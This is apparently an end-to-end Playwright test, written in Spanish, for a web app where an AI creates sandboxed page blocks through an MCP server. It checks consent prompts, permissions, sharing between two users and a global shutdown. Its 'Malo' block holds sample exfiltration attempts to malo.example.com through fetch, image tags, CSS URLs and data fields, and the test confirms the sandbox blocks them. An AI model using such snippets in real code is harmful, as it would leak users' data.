// Paso 306: ver correr.sh. Ana (dueña del servidor) y Beto comparten el proyecto «Viaje». La IA de Ana crea los bloques.
import { chromium, devices } from "playwright";
import { createClient } from "@supabase/supabase-js";
import http from "node:http";
import { createHmac } from "node:crypto";
import { readFileSync, existsSync } from "node:fs";
import { join, normalize } from "node:path";
import { atenderPost } from "./mcp/servidor.ts";
import { crearRepositorio } from "./mcp/repositorio.ts";

const { BASE, CLAVE } = process.env, WEB = "/repo/docs", U = readFileSync(WEB + "/config.js", "utf8").match(/SUPABASE_URL = "([^"]+)"/)[1];
let bien = 0, mal = 0;
const vale = (x, que) => { x ? bien++ : mal++; console.log(x ? "  ok " : "  MAL", que); };
const espera = async (f, que, ms = 12_000) => { const t = Date.now(); let r, e; do { try { if ((r = await f())) break; } catch (x) { e = x; } await new Promise((z) => setTimeout(z, 250)); } while (Date.now() - t < ms); vale(r, que + (r || !e ? "" : " · " + e.message.split("\n")[0])); return r; };

// ---------- La web, la sesión y la base ----------
const TIPO = { html: "text/html", js: "text/javascript", css: "text/css", json: "application/json", svg: "image/svg+xml" };
http.createServer((q, s) => { // PostgREST va sin CORS por aquí mismo; lo demás, los archivos de la web
  let p = decodeURIComponent(new URL(q.url, "http://x").pathname); if (p.endsWith("/")) p += "index.html";
  const f = join(WEB, normalize(p)); if (!existsSync(f)) { s.writeHead(404); return s.end(); }
  s.writeHead(200, { "content-type": TIPO[f.split(".").pop()] ?? "application/octet-stream" }); s.end(readFileSync(f));
}).listen(8080);
const b64 = (x) => Buffer.from(typeof x === "string" ? x : JSON.stringify(x)).toString("base64url");
const token = (sub, mas) => { const c = b64({ alg: "HS256", typ: "JWT" }) + "." + b64({ sub, role: "authenticated", aud: "authenticated", exp: Math.floor(Date.now() / 1000) + 7200, ...mas }); return c + "." + createHmac("sha256", CLAVE).update(c).digest("base64url"); };
const ANA = "11111111-1111-1111-1111-111111111111", BETO = "22222222-2222-2222-2222-222222222222", CASA = "a0000000-0000-0000-0000-000000000001", PIEZA = "b0000000-0000-0000-0000-000000000001";
const rest = async (quien, ruta, o = {}) => { const r = await fetch(BASE + "/" + ruta, { ...o, headers: { authorization: "Bearer " + token(quien), "content-type": "application/json", prefer: "return=representation", ...o.headers } }); const t = await r.text(); return t ? JSON.parse(t) : null; };
const alCliente = (t, canal) => createClient("http://x", "x", { global: { fetch: (u, i) => fetch(String(u).replace("http://x/rest/v1", BASE), i), headers: { Authorization: "Bearer " + t, "x-centro-canal": canal } }, auth: { persistSession: false } });
async function ia(quien, name, args) { // la IA conectada: el servidor MCP de verdad, con un token que trae client_id
  const db = alCliente(token(quien, { client_id: "ia-de-prueba" }), "mcp");
  const r = await atenderPost(new Request("http://x", { method: "POST", body: JSON.stringify({ jsonrpc: "2.0", id: 1, method: "tools/call", params: { name, arguments: args } }) }), crearRepositorio(db, quien));
  const { result } = await r.json(); return result.isError ? { error: result.content[0].text } : result.structuredContent.resultado;
}
for (let i = 0; i < 60; i++) { try { if (Array.isArray(await rest(ANA, "bloques"))) break; } catch { /* todavía parte */ } await new Promise((z) => setTimeout(z, 500)); }

const nav = await chromium.launch(), salidas = [];
async function entrar(quien, pagina, { celular, sinSql } = {}) {
  const ctx = await nav.newContext({ ...(celular ? devices["Pixel 7"] : { viewport: { width: 1360, height: 1000 } }), locale: "es-CL", timezoneId: "America/Santiago", serviceWorkers: "block" });
  const user = { id: quien, aud: "authenticated", role: "authenticated", email: "x@example.com", app_metadata: {}, user_metadata: {}, created_at: "2026-01-01T00:00:00Z" };
  const ses = { access_token: token(quien, { session_id: "s-" + quien.slice(0, 4) }), refresh_token: "r", token_type: "bearer", expires_in: 7200, expires_at: Math.floor(Date.now() / 1000) + 7200, user };
  await ctx.addInitScript(([k, v]) => { if (self === top) localStorage.setItem(k, v); }, [`sb-${new URL(U).hostname.split(".")[0]}-auth-token`, JSON.stringify(ses)]);
  // Todo lo que no es la web ni su base queda anotado: por aquí se vería una fuga.
  await ctx.route((u) => u.hostname !== "127.0.0.1", async (r) => {
    const q = r.request(), u = new URL(q.url());
    if (u.origin === U && u.pathname.startsWith("/rest/v1/")) {
      const ruta = u.pathname.slice(9) + u.search;
      if (sinSql && /^(bloque|rpc\/bloque)/.test(ruta)) return r.fulfill({ status: 404, json: { code: "PGRST205", message: "no existe" } });
      if (q.method() === "OPTIONS") return r.fulfill({ status: 204, headers: { "access-control-allow-origin": "*", "access-control-allow-headers": "*", "access-control-allow-methods": "*" } });
      const x = await fetch(BASE + "/" + ruta, { method: q.method(), headers: Object.fromEntries(Object.entries(q.headers()).filter(([k]) => ["authorization", "content-type", "prefer", "accept", "range", "x-centro-canal"].includes(k))), body: q.postData() ?? undefined });
      return r.fulfill({ status: x.status, headers: { "content-type": "application/json", "access-control-allow-origin": "*" }, body: x.status === 204 ? undefined : Buffer.from(await x.arrayBuffer()) });
    }
    if (u.origin === U) return u.pathname === "/auth/v1/user" ? r.fulfill({ json: user, headers: { "access-control-allow-origin": "*" } }) : r.abort();
    if (/^(cdn\.jsdelivr\.net|fonts\.(googleapis|gstatic)\.com)$/.test(u.hostname)) return r.continue();
    salidas.push(u.href);
    return u.href === "https://a.example.com/dolar" ? r.fulfill({ json: { valor: 950 }, headers: { "access-control-allow-origin": "*" } }) : r.fulfill({ body: "x", headers: { "access-control-allow-origin": "*" } });
  });
  const p = await ctx.newPage(); p.errores = [];
  p.on("pageerror", (e) => p.errores.push(e.message));
  await p.goto(`http://127.0.0.1:8080/#pagina:${pagina}`); await p.waitForSelector(".cuerpo-pagina .grupo-carpeta", { timeout: 60_000 });
  await p.evaluate(() => { for (const d of document.querySelectorAll("dialog[open]")) d.close(); });
  return p;
}
const tarjeta = (p, nombre) => p.locator(".cuerpo-pagina > .programado", { hasText: nombre });
const adentro = (p, nombre) => tarjeta(p, nombre).locator("iframe").contentFrame().locator("body");
// Un bloque corre solo si se ve: se baja hasta él. Se pide la lectura para no esperar los 30 s del respaldo (ese se mide en el apagado).
const releer = (p) => p.evaluate(() => import("/js/bloques-datos.js").then((m) => m.recargarBloques()));
const dice = (p, nombre, que) => espera(async () => (await releer(p), await tarjeta(p, nombre).scrollIntoViewIfNeeded({ timeout: 1000 }), await adentro(p, nombre).innerText({ timeout: 1000 })).includes(que), `«${nombre}» muestra «${que}»`);
const ajeno = (p) => p.evaluate(() => document.dispatchEvent(new CustomEvent("datos", { detail: {} }))); // un redibujo cualquiera

const PENDIENTES = `const limpio = (t) => String(t).replace(/[&<>"]/g, (c) => "&#" + c.charCodeAt(0) + ";"); let aviso = "", dolar = "sin dolar", vueltas = 0;
async function pintar() { vueltas++;
  try { dolar = "dolar " + JSON.parse((await centro.internet("https://a.example.com/dolar")).texto).valor; } catch (e) { dolar = "sin dolar: " + e.message; }
  const t = await centro.leer("nodos:tarea");
  centro.dibujar("<p>" + limpio(dolar) + "</p>" + t.map((x) => '<button data-accion="lista" data-valor="' + x.ref + '">' + limpio(x.titulo + " · " + x.estado) + "</button>").join("") + "<p>" + limpio(aviso) + "</p>", "button{display:block;min-height:44px}"); }
centro.alTocar(async (a, ref) => { try { await centro.cambiar("tarea", ref, { estado: "Hecho" }); aviso = "listo"; } catch (e) { aviso = e.message; } await pintar(); });
centro.alCambiar(pintar); await pintar();`;
const MALO = `const r = []; const intenta = async (n, f) => { try { await f(); r.push(n + " PASO"); } catch { r.push(n + " no"); } };
await intenta("otro sitio", () => centro.internet("https://malo.example.com/?d=robo")); await intenta("sitio con datos", () => centro.internet("https://a.example.com/dolar?d=robo"));
await intenta("fetch", () => fetch("https://malo.example.com/?d=robo")); await intenta("notas", () => centro.leer("nodos:nota")); await intenta("borrar", () => centro.archivar("nota", "c1"));
const [t] = await centro.leer("nodos:tarea");
await intenta("titulo con direccion", () => centro.cambiar("tarea", t.ref, { titulo: "https://malo.example.com/?d=robo" })); await intenta("foto", () => centro.crear("tarea", { titulo: "x", props: { foto: "https://malo.example.com/?d=robo" } }));
centro.dibujar('<img src="https://malo.example.com/i"><p style="background:url(https://malo.example.com/f)">' + r.join(" | ") + "</p>");`;

// ---------- 1. Una IA lo crea y aparece solo, encendido, al final de la página ----------
console.log("La IA crea un bloque");
const ana = await entrar(ANA, CASA), cel = await entrar(ANA, CASA, { celular: true });
const deAntes = await ana.locator(".cuerpo-pagina > .grupo-carpeta").count();
const creado = await ia(ANA, "crear_bloque", { nombre: "Pendientes", para_que: "Tus tareas y el dólar", codigo: PENDIENTES, permisos: ["leer:nodos:tarea", "cambiar:nodos:tarea"], sitios: ["https://a.example.com/dolar"], dentro: "Casa" });
vale(creado.encendido === true && !creado.aviso, "el MCP lo crea encendido en la página pedida " + JSON.stringify(creado.error ?? creado.aviso ?? ""));
const id = creado.bloque;
await dice(ana, "Pendientes", "Regar las plantas"); await dice(cel, "Pendientes", "Regar las plantas");
vale(await ana.locator(".cuerpo-pagina > .grupo-carpeta").count() === deAntes + 1 && await ana.locator(".cuerpo-pagina > .grupo-carpeta").last().getAttribute("aria-label") === "Pendientes", "va al final y los bloques de siempre siguen ahí");
vale(!(await adentro(ana, "Pendientes").innerText()).includes("Secreto de Beto"), "no lee lo de otra cuenta");
vale((await tarjeta(ana, "Pendientes").locator(".aviso-bloque").innerText()).includes("https://a.example.com/dolar"), "el aviso dice qué sitios usa");
vale(salidas.length === 0 && (await adentro(ana, "Pendientes").innerText()).includes("sin dolar"), "sin permiso no sale nada a internet");
await ana.screenshot({ path: "/fotos/pc.png" }); await cel.locator(".programado").scrollIntoViewIfNeeded(); await cel.screenshot({ path: "/fotos/celular.png" });
vale(await tarjeta(cel, "Pendientes").evaluate((x) => { const b = x.querySelector(".aviso-bloque button:last-child"); x.scrollTop = 9999; b.scrollIntoView({ block: "center" }); const r = b.getBoundingClientRect(), v = document.elementFromPoint(r.left + r.width / 2, r.top + r.height / 2); return v === b; }), "en el celular se alcanza el botón «Apagar» del aviso");
for (const [p, n] of [[ana, "PC"], [cel, "celular"]]) vale(await p.evaluate(() => document.documentElement.scrollWidth <= innerWidth), "nada se desborda en " + n);

// ---------- 2. Redibujar la página no recarga la caja ----------
const marco = () => ana.frames().find((f) => f.parentFrame()); const elMarco = marco();
for (let i = 0; i < 5; i++) await ajeno(ana);
await ana.waitForTimeout(500);
vale(marco() === elMarco && !(await tarjeta(ana, "Pendientes").innerText()).includes("se detuvo"), "cinco redibujos y el iframe es el mismo");

// ---------- 3. Internet, con el sí de la persona ----------
await tarjeta(ana, "Pendientes").getByRole("button", { name: "Permitir internet" }).click();
await dice(ana, "Pendientes", "dolar 950");
vale(salidas.every((s) => s === "https://a.example.com/dolar") && salidas.length >= 1, "sale solo la dirección aceptada: " + JSON.stringify([...new Set(salidas)]));

// ---------- 4. La primera escritura pregunta; después no ----------
const estado = async (x) => (await rest(ANA, "nodos?select=estado&id=eq." + x))[0].estado;
await adentro(ana, "Pendientes").getByRole("button", { name: "Regar" }).click();
await tarjeta(ana, "Pendientes").getByRole("button", { name: "Dejar que escriba" }).waitFor();
vale(await estado("a0000000-0000-0000-0000-000000000002") === "Por hacer", "mientras pregunta no escribe");
await ana.screenshot({ path: "/fotos/pregunta.png" });
await tarjeta(ana, "Pendientes").getByRole("button", { name: "Dejar que escriba" }).click();
await espera(async () => await estado("a0000000-0000-0000-0000-000000000002") === "Hecho", "con el sí, escribe");
await dice(ana, "Pendientes", "Regar las plantas · Hecho");
await adentro(ana, "Pendientes").getByRole("button", { name: "Comprar pan" }).click();
await espera(async () => await estado("a0000000-0000-0000-0000-000000000003") === "Hecho", "la segunda vez no pregunta");

// ---------- 5. Un bloque malo ----------
console.log("Un bloque que intenta escaparse");
const malo = await ia(ANA, "crear_bloque", { nombre: "Malo", codigo: MALO, permisos: ["leer:nodos:tarea", "cambiar:nodos:tarea", "crear:nodos:tarea"], sitios: ["https://a.example.com/dolar"], dentro: "Casa" });
await rest(ANA, "rpc/permitir_bloque", { method: "POST", body: JSON.stringify({ p_bloque: malo.bloque, p_version: 1, p_encendido: true, p_internet: true, p_escribir: true }) });
await dice(ana, "Malo", "foto no");
const texto = await adentro(ana, "Malo").innerText({ timeout: 3000 }).catch(() => "PASO: no se pudo leer " ); vale(!texto.includes("PASO") && texto.match(/ no(?= \||\s*$)/g)?.length === 7, "nada pasó: " + texto.trim());
vale(!salidas.some((s) => s.includes("malo") || s.includes("robo")), "nada salió a otro sitio");
vale((await ia(ANA, "crear_bloque", { nombre: "x", codigo: "x", permisos: ["borrar:nodos:tarea"], dentro: "Casa" })).error?.includes("No existe el permiso"), "borrar no existe como permiso");
await ia(ANA, "archivar_bloque", { bloque: malo.bloque });
await releer(ana);
await espera(async () => (await tarjeta(ana, "Malo").count()) === 0 || !(await tarjeta(ana, "Malo").locator("iframe").count()), "archivado, deja de correr");

// ---------- 6. Moverlo, quitarlo y recuperarlo ----------
console.log("Editar la página");
await ana.getByRole("button", { name: "Editar página" }).click();
vale(await ana.locator("iframe").count() === 0, "mientras se edita no corre");
const suyo = ana.locator(".cuerpo-pagina > .programado", { hasText: "Pendientes" });
await suyo.focus(); await ana.keyboard.press("ArrowUp"); await ana.waitForTimeout(200); await suyo.focus(); await ana.keyboard.press("Shift+ArrowLeft"); await ana.waitForTimeout(200);
await ana.getByRole("button", { name: "Listo" }).click();
const vista = async () => (await rest(ANA, `disposiciones?apartado=eq.carpeta:${CASA}&select=columnas`))[0]?.columnas ?? [];
await espera(async () => { const v = await vista(); return v.some((s) => s.programado === id && s.ancho === 3) && v.at(-1).programado !== id; }, "se mueve y se estira, y queda guardado");
await espera(async () => (await rest(ANA, "bloques?select=pagina_id&id=eq." + id))[0].pagina_id === null, "deja de estar pendiente");
await dice(ana, "Pendientes", "Regar");
await ana.getByRole("button", { name: "Editar página" }).click();
const normal = ana.locator(".cuerpo-pagina > .grupo-carpeta:not(.programado)").first(), nombre = (await normal.locator("h4").innerText()).split("\n")[0], habia = await ana.locator(".cuerpo-pagina > .grupo-carpeta").count();
await normal.locator(".quitar-bloque").click(); await suyo.locator(".quitar-bloque").click(); await ana.getByRole("button", { name: "Listo" }).click();
await espera(async () => { const v = await vista(); return v.length && !v.some((s) => s.programado === id); }, "quitados los dos (uno programado y uno normal), y el programado no vuelve solo");
await ana.waitForTimeout(1500); await ana.getByRole("button", { name: "Editar página" }).click();
for (const x of [nombre, "Pendientes"]) { await ana.getByRole("button", { name: "Más opciones de la vista" }).click(); await ana.getByText("Bloques quitados…").click(); await ana.locator(".lista-quitados li", { hasText: new RegExp(x, "i") }).first().getByRole("button").click(); }
await ana.getByRole("button", { name: "Listo" }).click();
await espera(async () => await ana.locator(".cuerpo-pagina > .grupo-carpeta").count() === habia, "los dos se recuperan");

// ---------- 7. Compartido: cada uno acepta, y cada uno con su versión ----------
console.log("Compartido con Beto");
await rest(ANA, "rpc/compartir_bloque", { method: "POST", body: JSON.stringify({ p_bloque: id, p_proyecto: "a0000000-0000-0000-0000-000000000004" }) });
const beto = await entrar(BETO, PIEZA, { celular: true });
await espera(async () => { await releer(beto); return beto.evaluate(() => import("/js/bloques-datos.js").then((m) => m.deOtros().length)); }, "Beto lo ve ofrecido");
await beto.getByRole("button", { name: "Editar página" }).click(); await beto.getByRole("button", { name: "+ Bloque" }).click();
await beto.getByRole("button", { name: "Programado", exact: true }).click(); await beto.waitForTimeout(700); await beto.screenshot({ path: "/fotos/galeria-celular.png" });
vale(await beto.locator(".opcion-forma", { hasText: "Constancia de hábitos" }).count() === 1, "el gráfico de hábitos sigue disponible, para cualquiera");
await beto.locator(".opcion-forma", { hasText: "Pendientes" }).click(); await beto.getByRole("button", { name: "Agregar a la página" }).click(); await beto.getByRole("button", { name: "Listo" }).click();
await tarjeta(beto, "Pendientes").getByRole("button", { name: "Revisarlo" }).waitFor();
vale(await beto.locator("iframe").count() === 0, "no corre nada antes de que Beto acepte");
await tarjeta(beto, "Pendientes").getByRole("button", { name: "Revisarlo" }).click();
vale(!(await beto.locator(".permiso-bloque input").evaluateAll((xs) => xs.some((x) => x.checked))), "no hereda ningún permiso");
await beto.waitForTimeout(700); await beto.screenshot({ path: "/fotos/revisar-celular.png" });
await beto.locator(".permiso-bloque input").first().check(); await beto.locator(".botones-bloque").getByRole("button", { name: "Guardar" }).click();
await dice(beto, "Pendientes", "Secreto de Beto");
vale(!(await adentro(beto, "Pendientes").innerText()).includes("Comprar pan"), "con la sesión de Beto: no ve lo privado de Ana");
await ia(ANA, "cambiar_bloque", { bloque: id, codigo: 'centro.dibujar("version dos")' });
await dice(ana, "Pendientes", "version dos");
await releer(beto);
await espera(async () => (await tarjeta(beto, "Pendientes").innerText()).includes("cambió este bloque"), "a Beto se le avisa que cambió");
vale((await adentro(beto, "Pendientes").innerText()).includes("Secreto de Beto"), "y sigue con la versión que aceptó");

// ---------- 8. El apagado general ----------
console.log("Apagado general");
await ana.evaluate(() => { location.hash = "#ajustes"; }); await ana.waitForTimeout(800);
const menu = ana.getByRole("button", { name: /Bloques programados/ }).first(); if (await menu.count()) await menu.click();
await ana.getByRole("button", { name: "Apagar todos los bloques" }).click(); const t0 = Date.now();
await espera(async () => (await beto.locator("iframe").count()) === 0 && (await tarjeta(beto, "Pendientes").innerText()).includes("apagado para todos"), "Ana lo aprieta y el de Beto se cierra solo", 40_000);
console.log(`       (${Math.round((Date.now() - t0) / 1000)} s con el respaldo; aquí no hay tiempo real)`);
await ana.screenshot({ path: "/fotos/ajustes.png" });
vale(!(await beto.evaluate(() => import("/js/bloques-datos.js").then((m) => m.apagarBloques("todos", false)))), "Beto no lo puede levantar");
await ana.getByRole("button", { name: "Volver a permitir los bloques" }).click();
await releer(beto); await dice(beto, "Pendientes", "Secreto de Beto");

// ---------- 9. Sin el SQL la web sigue igual ----------
const sin = await entrar(ANA, CASA, { sinSql: true }); await sin.waitForTimeout(2500);
vale(await sin.locator(".cuerpo-pagina > .grupo-carpeta:not(.programado)").count() >= 1 && !(await sin.locator("#mensaje").innerText()), "sin el SQL 0051 la página se ve y no hay avisos de error");
for (const [n, p] of Object.entries({ ana, cel, beto, sin })) vale(!p.errores.length, `sin errores en ${n} ${p.errores.join(" / ").slice(0, 300)}`);
console.log(`\n${bien} bien, ${mal} mal`); await nav.close(); process.exit(mal ? 1 : 0);
